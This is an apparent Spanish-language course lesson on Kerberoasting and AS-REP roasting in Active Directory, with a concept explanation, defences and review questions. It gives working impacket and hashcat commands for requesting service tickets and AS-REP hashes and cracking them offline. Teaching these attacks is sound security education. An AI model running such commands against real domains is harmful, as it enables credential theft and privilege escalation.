# 🔥 Kerberoasting y AS-REP roasting

<img src="../0-assets/01-roasting.svg" alt="Ataques de roasting" width="100%">

---

## 🎯 Objetivos de aprendizaje

- Ejecutar un Kerberoasting
- Ejecutar un AS-REP roasting
- Entender por qué funcionan
- Conocer sus defensas

---

## 📚 Roasting: crackear sin tocar la cuenta

Los ataques de **roasting** piden a Kerberos material cifrado con el hash de una cuenta y lo **crackean offline** (semana 15). No tocan la cuenta atacada: no hay intentos fallidos, no hay bloqueo.

---

## 🔥 Kerberoasting

Cualquier usuario del dominio puede pedir el **TGS** de una cuenta de servicio (que tenga **SPN**). Ese TGS va cifrado con el hash de la cuenta de servicio. Lo crackeas offline:

```bash
# 1. Pedir los TGS de cuentas con SPN
impacket-GetUserSPNs -request -dc-ip DC_IP empresa.local/usuario:clave -outputfile kerb.txt
# 2. Crackear offline (semana 15)
hashcat -m 13100 -a 0 kerb.txt /usr/share/wordlists/rockyou.txt
```

Si la cuenta de servicio tiene **contraseña débil** y es **privilegiada**, acabas de conseguir sus credenciales. Muchas cuentas de servicio son Domain Admin: por eso Kerberoasting es tan temido.

---

## 🌙 AS-REP roasting

Si una cuenta tiene la **preautenticación de Kerberos desactivada**, cualquiera puede pedir su **AS-REP**, cifrado con el hash de la cuenta, y crackearlo:

```bash
# Cuentas sin preautenticación
impacket-GetNPUsers -dc-ip DC_IP empresa.local/ -usersfile usuarios.txt -no-pass
hashcat -m 18200 -a 0 asrep.txt rockyou.txt
```

No necesitas ni credenciales si conoces nombres de usuario.

---

## 🛡️ Defensas

| Ataque | Defensa |
| --- | --- |
| Kerberoasting | Contraseñas de servicio **25+ caracteres** o **gMSA**; AES en vez de RC4; monitorizar 4769 |
| AS-REP roasting | **Activar** la preautenticación en todas las cuentas |

> 💡 El patrón es el mismo: el ataque es gratis para el atacante, pero un hash de contraseña **fuerte** no se crackea. La defensa es la **fortaleza de la contraseña**, no impedir la petición.

---

## ✅ Comprueba que entendiste

1. ¿Por qué el roasting no bloquea la cuenta atacada?
2. ¿Qué condición hace a una cuenta Kerberoastable? ¿Y AS-REP roasteable?
3. ¿Cuál es la defensa de fondo contra ambos?

[← Volver a la semana](../README.md) · [Siguiente: Movimiento lateral →](02-movimiento-lateral.md)